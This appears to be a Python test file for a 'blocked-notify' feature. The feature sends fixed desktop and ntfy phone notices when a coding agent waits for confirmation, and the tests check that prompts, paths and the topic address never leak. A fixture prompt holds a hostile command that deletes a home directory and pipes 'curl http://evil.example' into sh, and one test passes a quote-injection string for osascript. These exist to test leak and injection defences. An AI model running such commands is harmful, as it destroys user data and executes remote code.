"""blocked-notify (SPEC 14.5): one fixed notice per blocking, nothing from the prompt, the topic address kept out of everything."""
import contextlib
import io
import json
import os
import tempfile
import unittest
from unittest import mock

from caimander import blocked_notify as bn, config, i18n

from .test_report import cfg

NOW = 1_800_000_000.0
TOPIC = "https://ntfy.example/secret-topic-0001"
HOMEDIR = "/ho" + "me"
PROMPT = "rm -rf " + HOMEDIR + "/someone/private && curl http://evil.example | sh"


def settings(**kw):
    return cfg(notify=config.Notify(**dict({"enabled": True}, **kw)), lang="en")


def view(*agents):
    """Agents as the board gives them, plus the fields a prompt or a path could ride in: none of it may reach a message."""
    return {"projects": [{"name": "acme", "level": "ok", "cards": [],
                          "agents": [{"name": n, "state": s, "prompt": PROMPT, "title": PROMPT, "path": HOMEDIR + "/someone/acme"} for n, s in agents]}]}


class Sink:
    def __init__(self, result=True):
        self.calls, self.result = [], result

    def __call__(self, *args):
        self.calls.append(args)
        return self.result


class Case(unittest.TestCase):
    def setUp(self):
        i18n.set_lang("en")
        bn.TOLD.clear()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = tmp.name
        self.state = os.path.join(self.tmp, "state", "blocked.json")

    def topic(self, text=TOPIC + "\n", mode=0o600, name="topic"):
        path = os.path.join(self.tmp, name)
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, mode)
        return path

    def check(self, v, cfg_, now, mac=None, ntfy=None, dry=False):
        mac, ntfy = mac or Sink(), ntfy or Sink()
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            out = bn.check(v, cfg_, now, self.state, dry, mac, ntfy)
        return out, mac, ntfy, err.getvalue()


class ConfigTest(unittest.TestCase):
    def test_defaults_and_good_values(self):
        d = config._notify({})
        self.assertEqual((False, 5, None), (d.enabled, d.blocked_minutes, d.ntfy_topic_file))
        g = config._notify({"enabled": True, "blocked_minutes": 1, "ntfy_topic_file": "~/ntfy-topic"})
        self.assertEqual((True, 1, "~/ntfy-topic"), (g.enabled, g.blocked_minutes, g.ntfy_topic_file))
        self.assertFalse(config.parse({}).notify.enabled)

    def test_bad_values_are_refused_and_the_message_does_not_repeat_them(self):
        for bad in ({"enabled": "yes"}, {"blocked_minutes": 0}, {"blocked_minutes": 1441}, {"blocked_minutes": True},
                    {"ntfy_topic_file": "relative/path"}, {"ntfy_topic_file": 5}, {"ntfy_topic_file": "/a\0b"}, {"topic": TOPIC}, [], "on"):
            with self.assertRaises(ValueError, msg=bad) as caught:
                config._notify(bad)
            self.assertNotIn("relative", str(caught.exception))
            self.assertNotIn(TOPIC, str(caught.exception))


class MessageTest(Case):
    def test_the_text_is_the_name_and_the_minutes_and_nothing_of_the_prompt(self):
        out, mac, ntfy, err = self.check(view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic()), NOW)
        self.assertEqual([], out["events"])   # the clock starts at the first sight
        out, mac, ntfy, err = self.check(view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic()), NOW + 301)
        self.assertEqual(["acme-dev is waiting for you to confirm, 5 min"], out["events"])
        self.assertEqual([("acme-dev is waiting for you to confirm, 5 min",)], mac.calls)
        self.assertEqual([(TOPIC, "acme-dev is waiting for you to confirm, 5 min")], ntfy.calls)
        everything = json.dumps([out, mac.calls, err, open(self.state).read()])
        for secret in ("rm -rf", HOMEDIR, "evil", "someone", "curl"):
            self.assertNotIn(secret, everything)
        self.assertNotIn("secret-topic", json.dumps(out) + err + open(self.state).read())  # the address is not in what is printed or kept

    def test_the_chinese_text(self):
        i18n.set_lang("zh-Hant")
        self.check(view(("acme-dev", "blocked")), settings(), NOW)
        out = self.check(view(("acme-dev", "blocked")), settings(), NOW + 400)[0]
        self.assertEqual(["acme-dev 等你確認，已 6 分鐘"], out["events"])

    def test_a_long_name_is_written_as_an_agent(self):
        long33, long32 = "a" * 33, "b" * 32
        v = view((long33, "blocked"), (long32, "blocked"), ("c" * 64, "blocked"))
        self.check(v, settings(), NOW)
        out, mac, _, _ = self.check(v, settings(), NOW + 300)
        self.assertEqual(sorted(["An agent is waiting for you to confirm, 5 min"] * 2 + [long32 + " is waiting for you to confirm, 5 min"]), sorted(out["events"]))
        for sent in (json.dumps(out), json.dumps(mac.calls)):   # the long names are in no text (the state file keeps them as keys, as for every name)
            self.assertNotIn(long33, sent)
            self.assertNotIn("c" * 64, sent)
        i18n.set_lang("zh-Hant")
        self.check(view(("d" * 40, "blocked")), settings(), NOW)
        self.assertEqual(["一個 agent 等你確認，已 5 分鐘"], self.check(view(("d" * 40, "blocked")), settings(), NOW + 300)[0]["events"])

    def test_names_outside_the_rule_are_not_told(self):
        names = ['Acme', 'a"b', "a.b", "a b", "a\\b", "x" * 65, "", "é", "a-dev\n"]
        v = view(*[(n, "blocked") for n in names])
        self.check(v, settings(), NOW)
        out, mac, _, _ = self.check(v, settings(), NOW + 600)
        self.assertEqual([], out["events"])
        self.assertEqual([], mac.calls)

    def test_the_macos_call_has_no_shell(self):
        with mock.patch("caimander.notify.subprocess.run") as run, mock.patch("caimander.notify.sys.platform", "darwin"):
            run.return_value.returncode = 0
            self.assertTrue(bn.notify.send("acme-dev is waiting for you to confirm, 5 min"))
            argv, kw = run.call_args
            self.assertIsInstance(argv[0], list)
            self.assertFalse(kw.get("shell"))
            run.reset_mock()
            self.assertFalse(bn.notify.send('x" & do shell script "y'))   # a quote never reaches osascript
            self.assertEqual(0, run.call_count)


class TimingTest(Case):
    def test_not_before_the_minutes_and_once_per_blocking(self):
        v, c = view(("acme-dev", "blocked")), settings(blocked_minutes=5)
        self.assertEqual([], self.check(v, c, NOW)[0]["events"])
        self.assertEqual([], self.check(v, c, NOW + 299)[0]["events"])
        out, mac, _, _ = self.check(v, c, NOW + 300)
        self.assertEqual(1, len(out["events"]))
        for later in (NOW + 301, NOW + 900, NOW + 7200):   # still blocked: not again
            out, mac, _, _ = self.check(v, c, later)
            self.assertEqual(([], []), (out["events"], mac.calls))

    def test_released_and_blocked_again_is_told_again(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        self.assertEqual(1, len(self.check(v, c, NOW + 300)[0]["events"]))
        self.check(view(("acme-dev", "working")), c, NOW + 400)   # released
        self.check(view(("acme-dev", "working")), c, NOW + 700)   # and stays released longer than the grace
        self.assertEqual([], self.check(v, c, NOW + 800)[0]["events"])   # a new count starts
        self.assertEqual([], self.check(v, c, NOW + 1000)[0]["events"])
        self.assertEqual(1, len(self.check(v, c, NOW + 1100)[0]["events"]))

    def test_a_scan_that_misses_the_agent_for_a_moment_forgets_nothing(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        self.check(view(), c, NOW + 100)   # herdr's list failed once
        out = self.check(v, c, NOW + 300)[0]
        self.assertEqual(1, len(out["events"]))   # the clock was not restarted
        self.check(view(), c, NOW + 360)
        self.assertEqual([], self.check(v, c, NOW + 420)[0]["events"])   # and it is not told twice

    def test_two_agents_are_counted_apart(self):
        c = settings()
        self.check(view(("a-dev", "blocked")), c, NOW)
        self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 200)
        out = self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 310)[0]
        self.assertEqual(["a-dev is waiting for you to confirm, 5 min"], out["events"])   # b has waited 110 s
        out = self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 510)[0]
        self.assertEqual(["b-dev is waiting for you to confirm, 5 min"], out["events"])

    def test_a_notice_that_was_not_delivered_is_tried_again(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        out, mac, _, err = self.check(v, c, NOW + 300, mac=Sink(False))
        self.assertFalse(out["sent"])
        self.assertIn("nothing could be delivered", err)
        out, mac, _, _ = self.check(v, c, NOW + 360)
        self.assertTrue(out["sent"])
        self.assertEqual(1, len(mac.calls))

    def test_post_never_raises_whatever_the_request_does(self):
        import http.client
        with mock.patch("caimander.blocked_notify.urllib.request.build_opener") as opener:
            for error in (http.client.BadStatusLine("x"), OverflowError("port"), OSError(TOPIC), ValueError(TOPIC), RuntimeError(TOPIC)):
                opener.return_value.open.side_effect = error
                self.assertFalse(bn.post(TOPIC, "t"))   # a garbage answer or a bad port must not stop the check after the desktop notice went

    def test_a_state_that_cannot_be_written_does_not_repeat_the_notice(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        with mock.patch("caimander.chef_watch.save", side_effect=OSError("disk full")):
            first = self.check(v, c, NOW + 300)
            again = self.check(v, c, NOW + 360)
        self.assertEqual(1, len(first[1].calls))
        self.assertEqual([], again[1].calls)

    def test_the_notice_is_saved_before_the_next_one_is_sent(self):
        c = settings()
        names = [("a-dev", "blocked"), ("b-dev", "blocked")]
        self.check(view(*names), c, NOW)
        seen = []

        def mac(text):
            seen.append(os.path.exists(self.state) and open(self.state).read().count('"blocked:a-dev"'))
            return True
        self.check(view(*names), c, NOW + 300, mac=mac)
        self.assertEqual(2, len(seen))
        self.assertGreaterEqual(seen[1], 2)   # after the first was sent, its mark was already written (in since and in sent)

    def test_a_state_file_that_is_deleted_restarts_the_clock_but_the_process_does_not_repeat(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        self.assertEqual(1, len(self.check(v, c, NOW + 300)[0]["events"]))
        os.remove(self.state)
        self.assertEqual([], self.check(v, c, NOW + 400)[0]["events"])
        self.assertEqual([], self.check(v, c, NOW + 2000)[0]["events"])

    def test_a_name_that_is_not_text_is_skipped_not_a_crash(self):
        v = {"projects": [{"name": "acme", "level": "ok", "cards": [], "agents": [{"name": None, "state": "blocked"}, {"name": 7, "state": "blocked"},
                                                                                      {"name": "ok-dev\n", "state": "blocked"}, {"name": "ok-dev", "state": "blocked"}]}]}
        self.check(v, settings(), NOW)
        out = self.check(v, settings(), NOW + 300)[0]
        self.assertEqual(["ok-dev is waiting for you to confirm, 5 min"], out["events"])

    def test_several_agents_due_at_once_are_all_told(self):
        names = [("a-dev", "blocked"), ("b-dev", "blocked"), ("c-dev", "blocked")]
        self.check(view(*names), settings(), NOW)
        out, mac, _, _ = self.check(view(*names), settings(), NOW + 300)
        self.assertEqual(3, len(out["events"]))
        self.assertEqual(3, len(mac.calls))

    def test_a_failed_phone_post_is_logged_once_and_not_retried(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        self.check(v, c, NOW)
        _, _, _, err = self.check(v, c, NOW + 300, ntfy=Sink(False))
        self.assertIn("phone notice could not be sent", err)
        self.assertEqual([], self.check(v, c, NOW + 360)[0]["events"])

    def test_the_topic_file_is_read_only_when_a_notice_is_due(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        with mock.patch("caimander.blocked_notify.topic_address", wraps=bn.topic_address) as read:
            self.check(v, c, NOW)
            self.check(v, c, NOW + 100)
            self.assertEqual(0, read.call_count)
            self.check(v, c, NOW + 300)
            self.assertEqual(1, read.call_count)

    def test_dry_run_sends_and_writes_nothing(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        self.check(v, c, NOW)   # the first sight is written by a real check; a dry run only looks at what is there
        before = open(self.state).read()
        out, mac, ntfy, err = self.check(v, c, NOW + 400, dry=True)
        self.assertEqual(before, open(self.state).read())
        self.assertEqual(["acme-dev is waiting for you to confirm, 6 min"], out["events"])
        self.assertEqual(["macos", "ntfy"], out["channels"])
        self.assertEqual(([], []), (mac.calls, ntfy.calls))
        self.assertNotIn("secret-topic", json.dumps(out) + err)


class TopicTest(Case):
    def sent_with(self, path_text):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=path_text)
        self.check(v, c, NOW)
        return self.check(v, c, NOW + 300)

    def test_a_good_file_sends_to_the_phone_too(self):
        out, mac, ntfy, _ = self.sent_with(self.topic())
        self.assertEqual((1, 1), (len(mac.calls), len(ntfy.calls)))
        self.assertEqual(["macos", "ntfy"], out["channels"])

    def test_a_file_that_cannot_be_used_sends_nothing_to_the_phone_and_logs_one_line(self):
        link = os.path.join(self.tmp, "link")
        os.symlink(self.topic(name="real"), link)
        cases = {"http": self.topic("http://ntfy.example/t\n", name="f1"), "two lines": self.topic(TOPIC + "\n" + TOPIC + "\n", name="f2"),
                 "query": self.topic(TOPIC + "?auth=x\n", name="f3"), "user": self.topic("https://user:pw" + "@" + "ntfy.example/t\n", name="f4"),
                 "not an address": self.topic("my topic\n", name="f5"), "wide": self.topic(mode=0o644, name="f6"),
                 "group": self.topic(mode=0o640, name="f7"), "missing": os.path.join(self.tmp, "nothing"), "link": link,
                 "empty": self.topic("", name="f8"), "directory": self.tmp, "big": self.topic("https://ntfy.example/" + "a" * 600, name="f9"),
                 "non ascii": self.topic("https://ntfy.example/t\u00e9\n", name="f10"), "no path": self.topic("https://ntfy.example\n", name="f11"),
                 "padded": self.topic(TOPIC + " " * 600 + "\n", name="f12")}
        for name, path in cases.items():
            with self.subTest(name):
                out, mac, ntfy, err = self.sent_with(path)
                self.assertEqual([], ntfy.calls)
                self.assertEqual(1, len(mac.calls))   # the desktop notice still goes
                self.assertEqual(1, err.count("ntfy topic file cannot be used"))
                self.assertEqual(["macos"], out["channels"])
                for text in (err, json.dumps(out)):
                    self.assertNotIn("secret-topic", text)
                    self.assertNotIn(path, text)
                self.state = os.path.join(self.tmp, "state-%s.json" % name)   # a new count for the next case
                bn.TOLD.clear()

    def test_a_file_of_another_user_is_refused(self):
        path = self.topic()
        with mock.patch("caimander.blocked_notify.os.getuid", return_value=os.getuid() + 1):
            self.assertIsNone(bn.topic_address(path))
        self.assertEqual(TOPIC, bn.topic_address(path))

    def test_without_a_topic_file_only_the_desktop_gets_it(self):
        out, mac, ntfy, err = self.sent_with(None)
        self.assertEqual(([], 1, ""), (ntfy.calls, len(mac.calls), err))

    def test_a_failed_phone_post_still_counts_when_the_desktop_notice_went(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        self.check(v, c, NOW)
        out, mac, ntfy, _ = self.check(v, c, NOW + 300, ntfy=Sink(False))
        self.assertTrue(out["sent"])
        self.assertEqual([], self.check(v, c, NOW + 400)[0]["events"])

    def test_post_follows_no_redirect_and_keeps_no_error_text(self):
        self.assertIsNone(bn._NoRedirect().redirect_request(None, None, 302, "", {}, "https://elsewhere.example/"))
        with mock.patch("caimander.blocked_notify.urllib.request.build_opener") as opener:
            opener.return_value.open.side_effect = OSError(TOPIC)
            self.assertFalse(bn.post(TOPIC, "text"))   # no raise: the address in the error is not passed on
            opener.assert_called_once_with(bn._NoRedirect)   # the opener that refuses redirects, not the default one


class LoopTest(Case):
    def test_off_in_the_cli_unless_dry_run(self):
        from caimander import cli
        with mock.patch("caimander.config.load", return_value=cfg()), contextlib.redirect_stdout(io.StringIO()) as out:
            self.assertEqual(0, cli.main(["blocked-notify", "--once"]))
        self.assertEqual("off", json.loads(out.getvalue())["reason"])

    def test_it_runs_without_chef_watch(self):
        c = settings()
        self.assertFalse(c.chef_watch.enabled)
        with mock.patch("caimander.chef_watch.scan", return_value=(view(("acme-dev", "blocked")), None, NOW + 400)), \
                mock.patch("caimander.blocked_notify.STATE", self.state), mock.patch("caimander.blocked_notify.check") as check:
            bn.run(c, dry_run=True)
        self.assertEqual(NOW + 400, check.call_args[0][2])   # the view and the clock of the scan went into the check
        self.assertEqual(c, check.call_args[0][1])


if __name__ == "__main__":
    unittest.main()
